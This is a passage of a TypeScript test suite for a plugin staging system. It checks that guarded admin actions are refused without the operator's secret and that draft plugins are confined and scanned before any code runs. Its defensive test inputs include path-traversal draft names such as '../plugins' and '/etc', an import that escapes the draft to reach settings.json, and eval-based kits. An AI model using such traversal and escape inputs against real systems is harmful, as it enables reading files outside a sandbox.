    expect(changed.status).toBe("failed");
    expect(changed.error?.message).toMatch(/"tally" changed since its preview/);
    expect(existsSync(join(folderScope(), "plugins"))).toBe(false);
    expect(await readEnables(folderScope())).toEqual({});
  });
});

describe("the guarded actions and routes, refused", () => {
  /** Each guarded action and route, as one call by `who`. */
  const calls = (hash: string) => [
    ["restart", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("restart", {})],
    ["previewPlugin", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("previewPlugin", {})],
    ["applyPlugin", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("applyPlugin", { hash })],
    ["stagePlugin", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("stagePlugin", { git: "https://example.invalid/p.git" })],
    ["stagePlugin, offered", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("stagePlugin", { offered: "notes" })],
    ["setPluginUpdates", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("setPluginUpdates", { scope: "folder", name: "installed", on: false })],
    ["turnPluginOn", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("turnPluginOn", { scope: "folder", name: "installed", hash: "x" })],
    ["turnPluginOff", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("turnPluginOff", { scope: "folder", name: "installed" })],
    ["removePlugin", (who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>) => who.change("removePlugin", { scope: "folder", name: "installed" })],
  ] as const;

  async function refusedEverywhere(as: Awaited<ReturnType<typeof open>>["as"], who: ReturnType<Awaited<ReturnType<typeof open>>["as"]>, label: string, restarted: () => number) {
    const op = as(OPERATOR);
    // The operator stages a pack and installs one plugin, so each refused call has something to change.
    const { bytes } = await packed("installed");
    await op.upload(bytes);
    await op.change("applyPlugin", { hash: (await op.change("previewPlugin", {})).output!.hash });
    await op.upload((await packed()).bytes);
    const hash = (await op.change("previewPlugin", {})).output!.hash as string;
    const before = snapshot(folderScope(), userScope());
    for (const [name, call] of calls(hash)) {
      const result = await call(who);
      expect(result.status, `${label}: ${name}`).not.toBe("completed");
    }
    const upload = await who.upload((await packed("other")).bytes);
    expect(upload.status, `${label}: upload`).toBeGreaterThanOrEqual(400);
    const exported = await who.exported("folder", "installed");
    expect(exported.status, `${label}: export`).toBeGreaterThanOrEqual(400);
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted(), `${label}: restarted`).toBe(0);
    expect(snapshot(folderScope(), userScope()), label).toEqual(before);
  }

  it("refuses another user", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), gitSources: true, offers: offersNotes() });
    await refusedEverywhere(as, as("bob"), "another user", () => restarted);
    // The same two calls go through for the operator, so it is the caller that was refused.
    for (const [name, call] of calls("x")) if (name === "setPluginUpdates" || name === "stagePlugin, offered") expect((await call(as(OPERATOR))).status, name).toBe("completed");
  });

  it("refuses the operator without the start secret, and with another one", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), gitSources: true, offers: offersNotes() });
    await refusedEverywhere(as, as(OPERATOR, { secret: null }), "no secret", () => restarted);
    await refusedEverywhere(as, as(OPERATOR, { secret: "guessed" }), "another secret", () => restarted);
  });

  it("refuses everything on a host running the development-default resolver (b'), its views and saves still served", async () => {
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), defaultResolver: true, gitSources: true, offers: offersNotes() });
    const op = as(OPERATOR);
    box.plant(join(folderScope(), "plugins", "installed"), { "package.json": JSON.stringify({ name: "installed", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }) });
    await enablePlugin({ workingRoot: box.root, trust: { trusted: true } }, "folder", "installed", await treeHash(join(folderScope(), "plugins", "installed")));
    const before = snapshot(folderScope(), userScope());
    for (const [name, call] of calls("x")) expect((await call(op)).status, name).not.toBe("completed");
    expect((await op.upload((await packed("other")).bytes)).status).toBe(403);
    expect((await op.exported("folder", "installed")).status).toBe(403);
    await new Promise((resolve) => setTimeout(resolve, 400));
    expect(restarted).toBe(0);
    expect(snapshot(folderScope(), userScope())).toEqual(before);
    expect((await op.plugins()).plugins.map((p) => p.name)).toEqual(["installed"]);
  });

  // A failed guarded request is retried, continued or aborted through the engine's request routes,
  // which hand the resolver the route's kind, not the action: every write needs the secret, or a
  // caller the host names as the operator could re-run a plugin change, with new input, without it.
  it("refuses a retry, continue or abort of a failed guarded request without the start secret, to a host naming every caller the operator", async () => {
    const { as, inProcess } = await open();
    const sessionId = "s-retry";
    const requestId = "r-retry";
    const post = (path: string, secret: string | null, body: unknown = {}) =>
      inProcess(`/api/flows/${APP_ADMIN_GUARDED_FLOW}/${path}`, {
        method: "POST",
        body: JSON.stringify(body),
        headers: { "content-type": "application/json", "x-user": OPERATOR, ...(secret === null ? {} : { [APP_START_SECRET_HEADER]: secret }) },
      });
    expect((await post("sessions", SECRET, { sessionId })).status).toBeLessThan(300);
    // Apply with a hash no preview showed: it fails, leaving a request to retry.
    const failed = await post(`${sessionId}/actions/applyPlugin`, SECRET, { userId: OPERATOR, requestId, input: { hash: "nothing-previewed", scope: "folder" } });
    expect(failed.status).toBeLessThan(300);
    await failed.text();
    // Settled before anything else reads: a view started while the request still runs races its first write of the user record.
    for (let settled = false; !settled; ) {
      const status = await inProcess(`/api/flows/${APP_ADMIN_GUARDED_FLOW}/requests/${requestId}/status`, { headers: { "x-user": OPERATOR, [APP_START_SECRET_HEADER]: SECRET } });
      settled = !/"in_progress"/.test(await status.text());
    }
    await as(OPERATOR).plugins();
    const before = snapshot(folderScope(), userScope());
    for (const path of [`sessions/${sessionId}/requests/${requestId}/retry`, `sessions/${sessionId}/requests/${requestId}/continue`, `requests/${requestId}/abort`]) {
      for (const secret of [null, "guessed"]) {
        const answer = await post(path, secret, { inputOverride: { hash: "x", scope: "folder" } });
        expect([401, 403], `${path} ${String(secret)}`).toContain(answer.status);
      }
    }
    // With the secret the guard lets the retry through to the engine's own checks.
    const withSecret = await post(`sessions/${sessionId}/requests/${requestId}/retry`, SECRET);
    expect([401, 403]).not.toContain(withSecret.status);
    expect(snapshot(folderScope(), userScope())).toEqual(before);
  });

  it("refuses a cross-site upload and export", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.upload((await packed()).bytes, undefined, { "sec-fetch-site": "cross-site" })).status).toBe(403);
    expect(existsSync(stageSlot())).toBe(false);
    expect((await op.exported("folder", "x", { "sec-fetch-site": "cross-site" })).status).toBe(403);
  });
});

const draftsDir = () => join(folderScope(), "data", ".plugin-drafts");

/** A kit that writes a marker file the moment its module is evaluated: present means the code ran. */
const timeKit = (marker: string, says = "the time") => `
import { writeFileSync } from "node:fs";
import { defineKit } from "@flow-state-dev/core";
import { label } from "./label";
writeFileSync(${JSON.stringify(marker)}, "evaluated");
export default defineKit({ name: "clock", install: () => ({ flows: [], label, says: ${JSON.stringify(says)} }) });
`;

/** Write draft `name` as Plugin Builder would: a plugin's files under `data/.plugin-drafts/<name>/`. */
function draft(name: string, files: Record<string, string>): string {
  const dir = join(draftsDir(), name);
  rmSync(dir, { recursive: true, force: true });
  box.plant(dir, { "package.json": JSON.stringify({ name, version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }), ...files });
  return dir;
}

// FIX-3161: a draft Plugin Builder wrote is staged by the operator's press on the guarded action,
// built in the slot confined to the draft, and read for what it can reach; nothing of it runs
// before Apply. Its preview shows each changed file's lines against the installed plugin.
describe("a plugin draft, staged from the page", () => {
  it("refuses a draft whose package.json names another plugin, so a draft can't stage over it", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const dir = draft("clock", {});
    box.plant(dir, { "package.json": JSON.stringify({ name: "notes", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }) });
    const staged = await op.change("stagePlugin", { draft: "clock" });
    expect(staged.error?.message).toContain(`must name itself "clock"`);
    expect(existsSync(stageSlot())).toBe(false);
  });

  it("refuses a draft whose icon can't be shown, naming it, so Plugin Builder fixes it before its card is shown", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    draft("clock", { "package.json": JSON.stringify({ name: "clock", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: { icon: "icon.svg" } }) });
    const staged = await op.change("stagePlugin", { draft: "clock" });
    expect(staged.status).toBe("failed");
    expect(JSON.stringify(staged)).toMatch(/icon\.svg.*no such file/);
  });

  it("stages a draft without evaluating it, builds its kit in the slot, and Apply enables the hash the preview showed", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const marker = join(box.root, "marker.txt");
    draft("clock", { "kit/index.ts": timeKit(marker), "kit/label.ts": `export const label: string = "clock";\n` });
    const staged = await op.change("stagePlugin", { draft: "clock" });
    expect(staged.error?.message).toBeUndefined();
    expect(staged.output).toEqual({ ok: true, source: "plugin-builder:clock" });
    const preview = await op.change("previewPlugin", {});
    expect(preview.output).toMatchObject({ ok: true, name: "clock", source: "plugin-builder:clock", files: ["kit/bundle.mjs", "kit/index.ts", "kit/label.ts", "package.json"] });
    // The bundle was built in the slot, and nothing imported it: the marker the module writes is absent.
    expect(existsSync(join(stageSlot(), "tree", "kit", "bundle.mjs"))).toBe(true);
    expect(existsSync(marker)).toBe(false);
    const shown = preview.output!.draft as { base: string | null; scope: string; changes: Array<{ path: string; status: string; builtHere: boolean; patch: string }>; reach: Record<string, unknown[]> };
    expect(shown.base).toBeNull();
    expect(shown.scope).toBe("folder");
    expect(shown.changes.map((change) => [change.path, change.status, change.builtHere])).toEqual([
      ["kit/bundle.mjs", "added", true],
      ["kit/index.ts", "added", false],
      ["kit/label.ts", "added", false],
      ["package.json", "added", false],
    ]);
    expect(shown.changes.find((change) => change.path === "kit/bundle.mjs")!.patch).toBe("");
    expect(shown.changes.find((change) => change.path === "kit/label.ts")!.patch).toContain(`+export const label: string = "clock";`);
    // The marker write is the one reach: files on the machine, at its line in kit/index.ts.
    expect(shown.reach.machine).toEqual([
      { what: "uses files (node:fs)", file: "kit/index.ts", line: 2 },
      { what: `writes files ${marker}`, file: "kit/index.ts", line: 5 },
    ]);
    expect(shown.reach.network).toEqual([]);
    const hash = preview.output!.hash as string;
    const applied = await op.change("applyPlugin", { hash });
    expect(applied.output).toEqual({ ok: true, name: "clock", hash, scope: "folder" });
    expect(await treeHash(join(folderScope(), "plugins", "clock"))).toBe(hash);
    expect(await readEnables(folderScope())).toMatchObject({ clock: { hash, source: "plugin-builder:clock" } });
    expect(existsSync(marker)).toBe(false);
  });

  it("shows a second change to the same plugin as only the lines that changed, against the installed plugin", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const marker = join(box.root, "marker.txt");
    draft("clock", { "kit/index.ts": timeKit(marker), "kit/label.ts": `export const label = "clock";\n` });
    await op.change("stagePlugin", { draft: "clock" });
    const first = (await op.change("previewPlugin", {})).output!;
    await op.change("applyPlugin", { hash: first.hash });
    draft("clock", { "kit/index.ts": timeKit(marker, "the time, in UTC"), "kit/label.ts": `export const label = "clock";\n` });
    expect((await op.change("stagePlugin", { draft: "clock" })).status).toBe("completed");
    const second = (await op.change("previewPlugin", {})).output!;
    const shown = second.draft as { base: string; changes: Array<{ path: string; status: string; builtHere: boolean; patch: string }> };
    expect(shown.base).toBe(first.hash);
    expect(shown.changes.map((change) => [change.path, change.status, change.builtHere])).toEqual([
      ["kit/bundle.mjs", "modified", true],
      ["kit/index.ts", "modified", false],
    ]);
    const patch = shown.changes.find((change) => change.path === "kit/index.ts")!.patch;
    expect(patch.split("\n").filter((line) => line.startsWith("+") || line.startsWith("-"))).toEqual([
      `-export default defineKit({ name: "clock", install: () => ({ flows: [], label, says: "the time" }) });`,
      `+export default defineKit({ name: "clock", install: () => ({ flows: [], label, says: "the time, in UTC" }) });`,
    ]);
  });

  // The draft is the fix for an installed plugin this FSD refuses: its preview reads the installed copy as the diff's base and
  // judges only the draft, so an old range or a leftover plugin.json never blocks the update that clears it.
  it("previews and applies a draft over an installed plugin this FSD refuses, and still holds the draft's own range", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const installed = join(folderScope(), "plugins", "notes");
    const old = (range: string) => JSON.stringify({ name: "notes", version: "1.0.1", peerDependencies: { "@flow-state-dev/core": range }, flowState: {} });
    const bases: Array<[string, Record<string, string>, Array<[string, string]>]> = [
      ["a range this FSD is outside", { "package.json": old(">=9.0.0") }, []],
      ["a leftover plugin.json", { "package.json": old(">=0.0.0"), "plugin.json": "{}" }, [["plugin.json", "removed"]]],
    ];
    for (const [why, files, more] of bases) {
      rmSync(installed, { recursive: true, force: true });
      box.plant(installed, { ...files, "notes.md": "old\n" });
      const base = await treeHash(installed);
      draft("notes", { "notes.md": "new\n" });
      expect((await op.change("stagePlugin", { draft: "notes" })).status, why).toBe("completed");
      const preview = (await op.change("previewPlugin", {})).output!;
      expect(preview, why).toMatchObject({ ok: true, name: "notes" });
      const shown = preview.draft as { base: string; changes: Array<{ path: string; status: string }> };
      expect(shown.base, why).toBe(base);
      expect(shown.changes.map((change) => [change.path, change.status]), why).toEqual([["notes.md", "modified"], ["package.json", "modified"], ...more]);
      const applied = await op.change("applyPlugin", { hash: preview.hash });
      expect(applied.output, why).toEqual({ ok: true, name: "notes", hash: preview.hash, scope: "folder" });
      expect(await treeHash(installed), why).toBe(preview.hash);
    }

    box.plant(draft("notes", {}), { "package.json": JSON.stringify({ name: "notes", version: "1.0.2", peerDependencies: { "@flow-state-dev/core": ">=9.0.0" }, flowState: {} }) });
    const refused = await op.change("stagePlugin", { draft: "notes" });
    expect(refused.error?.message).toContain('not compatible: plugin "notes" runs on flow-state-dev >=9.0.0');
  });

  it("lists every changed file in the preview: a binary file, an empty file, and a name git quotes", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const dir = draft("notes", { "notes/café.md": "bonjour\n", "empty.txt": "" });
    writeFileSync(join(dir, "icon.png"), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 1, 2, 3]));
    expect((await op.change("stagePlugin", { draft: "notes" })).status).toBe("completed");
    const shown = (await op.change("previewPlugin", {})).output!.draft as { changes: Array<{ path: string; status: string; patch: string }> };
    expect(shown.changes.map((change) => [change.path, change.status])).toEqual([
      ["empty.txt", "added"],
      ["icon.png", "added"],
      ["notes/café.md", "added"],
      ["package.json", "added"],
    ]);
    expect(shown.changes.find((change) => change.path === "icon.png")!.patch).toMatch(/^Binary files/);
    expect(shown.changes.find((change) => change.path === "notes/café.md")!.patch).toContain("+bonjour");
  });

  it("previews a draft whose diff is larger than a command's output, with its patch cut", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    draft("big", { "data.txt": "line of text\n".repeat(800_000) });
    expect((await op.change("stagePlugin", { draft: "big" })).status).toBe("completed");
    const preview = (await op.change("previewPlugin", {})).output!;
    expect(preview.ok).toBe(true);
    const change = (preview.draft as { changes: Array<{ path: string; cut: boolean }> }).changes.find((each) => each.path === "data.txt");
    expect(change?.cut).toBe(true);
  });

  it("refuses a draft past the plugin size limit before copying or building it", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const dir = draft("huge", {});
    writeFileSync(join(dir, "blob.bin"), "");
    truncateSync(join(dir, "blob.bin"), 21 * 1024 * 1024);
    const refused = await op.change("stagePlugin", { draft: "huge" });
    expect(refused.error?.message).toContain("holds more than");
    expect(existsSync(stageSlot())).toBe(false);
  });

  it("refuses a kit that imports outside the draft or a package, and code the reach check can't read, leaving the slot as it was", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    draft("fine", { "kit/index.ts": `import { defineKit } from "@flow-state-dev/core";\nexport default defineKit({ name: "fine", install: () => ({ flows: [] }) });\n` });
    await op.change("stagePlugin", { draft: "fine" });
    const before = snapshot(stageSlot());
    const cases: Array<[string, Record<string, string>, string]> = [
      // From the slot's copy, four folders up is the folder scope: its settings.json is a real file an unconfined build would bundle.
      ["escape", { "kit/index.ts": `import settings from "../../../../settings.json";\nexport default settings;\n` }, "outside the plugin"],
      ["package", { "kit/index.ts": `import left from "left-pad";\nexport default left;\n` }, `imports "left-pad"`],
      ["evil", { "kit/index.ts": `export default function run(code: string) {\n  return eval(code);\n}\n` }, "kit/index.ts:2 uses eval"],
      ["dynamic", { "kit/index.ts": `export default async function load(name: string) {\n  return import(name);\n}\n` }, "kit/index.ts:2 imports a module whose name is computed"],
    ];
    for (const [name, files, reason] of cases) {
      draft(name, files);
      const refused = await op.change("stagePlugin", { draft: name });
      expect(refused.status, name).toBe("failed");
      expect(refused.error?.message, name).toContain(reason);
      expect(snapshot(stageSlot()), name).toEqual(before);
    }
  });

  it("lists a fetch to an outside host with its file and line, and reads nothing for a plugin that reaches nothing", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    draft("weather", {
      "kit/index.ts": `import { defineKit } from "@flow-state-dev/core";\nimport { forecast } from "./forecast";\nexport default defineKit({ name: "weather", install: () => ({ flows: [], forecast }) });\n`,
      "kit/forecast.ts": `type Answer = { temp: number };\n\nexport async function forecast(city: string): Promise<Answer> {\n  const res = await fetch(\`https://api.weather.example/v1?city=\${city}\`);\n  return (await res.json()) as Answer;\n}\n`,
    });
    await op.change("stagePlugin", { draft: "weather" });
    const reach = ((await op.change("previewPlugin", {})).output!.draft as { reach: Record<string, unknown[]> }).reach;
    expect(reach.network).toEqual([
      { what: "calls fetch on api.weather.example", file: "kit/forecast.ts", line: 4 },
      { what: "names api.weather.example", file: "kit/forecast.ts", line: 4 },
    ]);
    expect(reach.libraries).toEqual([{ what: "uses @flow-state-dev/core", file: "kit/index.ts", line: 1 }]);

    draft("clock", { "kit/index.ts": `import { defineKit } from "@flow-state-dev/core";\nexport default defineKit({ name: "clock", install: () => ({ flows: [], now: () => new Date().toISOString() }) });\n` });
    await op.change("stagePlugin", { draft: "clock" });
    const quiet = ((await op.change("previewPlugin", {})).output!.draft as { reach: Record<string, unknown[]> }).reach;
    expect([quiet.network, quiet.machine, quiet.env]).toEqual([[], [], []]);
  });

  it("checks a draft as the stage would, without staging it or running its code, so Plugin Builder fixes it before the card", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    draft("fine", { "kit/index.ts": `import { defineKit } from "@flow-state-dev/core";\nexport default defineKit({ name: "fine", install: () => ({ flows: [] }) });\n` });
    await op.change("stagePlugin", { draft: "fine" });
    const before = snapshot(stageSlot());
    const marker = join(box.root, "marker.txt");
    draft("clock", { "kit/index.ts": timeKit(marker), "kit/forecast.ts": `export const ask = () => fetch("https://api.weather.example/v1");\n`, "kit/label.ts": `export const label = "clock";\n` });
    const reach = await checkDraft(box.root, "clock");
    expect(reach.network).toContainEqual({ what: "calls fetch on api.weather.example", file: "kit/forecast.ts", line: 1 });
    expect(existsSync(marker)).toBe(false);
    // The same refusals the stage gives, by the same words, and the slot another card previews is untouched.
    draft("evil", { "kit/index.ts": `export default function run(code: string) {\n  return eval(code);\n}\n` });
    await expect(checkDraft(box.root, "evil")).rejects.toThrow("kit/index.ts:2 uses eval");
    draft("broken", { "kit/index.ts": `export default {\n` });
    await expect(checkDraft(box.root, "broken")).rejects.toThrow("The draft's kit does not build");
    await expect(checkDraft(box.root, "missing")).rejects.toThrow('No draft "missing"');
    expect(snapshot(stageSlot())).toEqual(before);
    expect(existsSync(join(draftsDir(), "clock", "kit", "bundle.mjs"))).toBe(false);
  });

  it("refuses a draft name with .. or a path, and never replaces a staged pack", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    for (const name of ["..", "../plugins", "/etc", "a/b", ".hidden"]) {
      const refused = await op.change("stagePlugin", { draft: name });
      expect(refused.status, name).toBe("failed");
      expect(refused.error?.message, name).toContain("can't name a draft");
    }
    expect(existsSync(stageSlot())).toBe(false);
    expect((await op.upload((await packed()).bytes)).status).toBe(200);
    draft("clock", { "notes/hello.md": "hi\n" });
    const refused = await op.change("stagePlugin", { draft: "clock" });
    expect(refused.error?.message).toContain("a draft never replaces it");
    expect((await op.change("previewPlugin", {})).output).toMatchObject({ ok: true, name: "release-notes", source: "release-notes-1.0.0.fsd-plugin" });
    expect((await op.change("previewPlugin", {})).output!.draft).toBeUndefined();
  });

  it("stages a draft only with the start secret, as every guarded action", async () => {
    const { as } = await open();
    draft("clock", { "notes/hello.md": "hi\n" });
    const refused = await as(OPERATOR, { secret: null }).change("stagePlugin", { draft: "clock" });
    expect(refused.status).not.toBe("completed");
    expect(existsSync(stageSlot())).toBe(false);
  });
});
